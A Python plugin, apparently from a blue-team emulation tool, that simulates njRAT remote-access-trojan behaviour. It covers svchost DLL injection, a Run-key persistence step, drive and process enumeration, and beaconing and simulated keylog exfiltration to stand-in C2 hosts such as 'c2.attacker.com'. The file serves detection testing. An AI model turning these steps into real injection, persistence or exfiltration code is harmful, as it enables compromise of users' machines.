"""
Plugin njRAT - Simula comportamento do RAT njRAT
"""

import time
import random
from typing import Dict, Any
from core.plugin_base import PluginBase
from utils.network import NetworkSimulator
from utils.process import ProcessSimulator
from utils.registry import RegistrySimulator
import winreg


class NjratPlugin(PluginBase):
    """Simula comportamentos do njRAT (RAT malicioso)."""

    def __init__(self):
        super().__init__()
        self.network = NetworkSimulator()
        self.process = ProcessSimulator()
        self.registry = RegistrySimulator()
        self.config = {}

    def get_metadata(self) -> Dict[str, Any]:
        return {
            'name': 'njRAT',
            'version': '0.7.7',
            'description': 'Simula comportamento de njRAT - Malicioso',
            'type': 'rat',
            'author': 'Blueteam',
            'behaviors': [
                'Comunicação C2 em HTTP/TCP',
                'Dormência com intervalos longos',
                'Injeção de DLL em svchost',
                'Modificação de arquivos de inicialização',
                'Enumeração de drives e arquivos',
                'Keylogging simulado',
                'Screenshot capture simulado'
            ]
        }

    def initialize(self, config: Dict[str, Any] = None) -> bool:
        """Inicializa o plugin njRAT."""
        try:
            self.config = config or {}
            self.log_info("njRAT plugin inicializado")
            return True
        except Exception as e:
            self.log_error(f"Erro ao inicializar: {str(e)}")
            return False

    def execute(self, duration: int = 60, *args, **kwargs) -> bool:
        """Executa simulação do njRAT."""
        try:
            self.log_info(f"Iniciando simulação njRAT por {duration}s")

            # C2 servers (típicos de njRAT)
            c2_hosts = [
                ("192.168.1.50", 5555),
                ("c2.attacker.com", 1337),
            ]

            # Simula injeção em svchost (típico de njRAT)
            self.log_info("Injetando em svchost.exe")
            svchost_procs = self.process.enumerate_processes("svchost")
            if len(svchost_procs) > 0:
                target_pid = svchost_procs[0][0]
                self.process.inject_thread(target_pid, r"C:\Windows\Temp\inject.dll")

            # Simula modificação de startup
            self.log_info("Modificando startup para persistência")
            startup_path = r"C:\ProgramData\Microsoft\Windows\Start Menu\Programs\Startup\update.exe"
            self.registry.create_registry_key(
                winreg.HKEY_CURRENT_USER,
                r"Software\Microsoft\Windows\CurrentVersion\Run"
            )

            # Simula enumeração de drives
            self.log_info("Enumerando unidades de disco")
            import string
            drives = [f"{d}:\\" for d in string.ascii_uppercase if random.random() > 0.5]
            self.log_debug(f"Drives enumerados: {drives}")

            # Simula enumeração de processos
            self.log_info("Enumerando processos em execução")
            processes = self.process.enumerate_processes()
            self.log_debug(f"Encontrados {len(processes)} processos")

            # Simula comunicação HTTP com C2 (njRAT é conhecido por usar HTTP)
            self.log_info("Simulando comunicação HTTP com C2")
            try:
                self.network.simulate_http_request("http://192.168.1.50:5555/api/checkin", timeout=2)
            except:
                pass

            # Dormência variável (comportamento de njRAT)
            self.log_info("Entrando em dormência variável")
            sleep_time = min(random.randint(3, 10), duration // 2)
            time.sleep(sleep_time)

            # Simula capture de screenshot (HTTP POST)
            self.log_info("Simulando captura de screenshot")
            self.network.create_tcp_connection(c2_hosts[0][0], c2_hosts[0][1], timeout=2)

            # Simula keylog data exfiltration
            self.log_info("Simulando exfiltração de keylog")
            for _ in range(random.randint(2, 4)):
                host, port = random.choice(c2_hosts)
                self.network.create_tcp_connection(host, port, timeout=2)
                time.sleep(random.randint(1, 3))

            # Simula tráfego C2 Final
            self.log_info("Comunicação C2 final")
            self.network.create_tcp_connection(c2_hosts[0][0], c2_hosts[0][1], timeout=2)

            self.log_info("Simulação njRAT concluída")
            return True

        except Exception as e:
            self.log_error(f"Erro na execução: {str(e)}")
            return False

    def cleanup(self) -> bool:
        """Limpa recursos do plugin."""
        try:
            self.network.stop()
            self.network.close_all_connections()
            self.process.cleanup_spawned_processes()
            self.log_info("Limpeza concluída")
            return True
        except Exception as e:
            self.log_error(f"Erro na limpeza: {str(e)}")
            return False
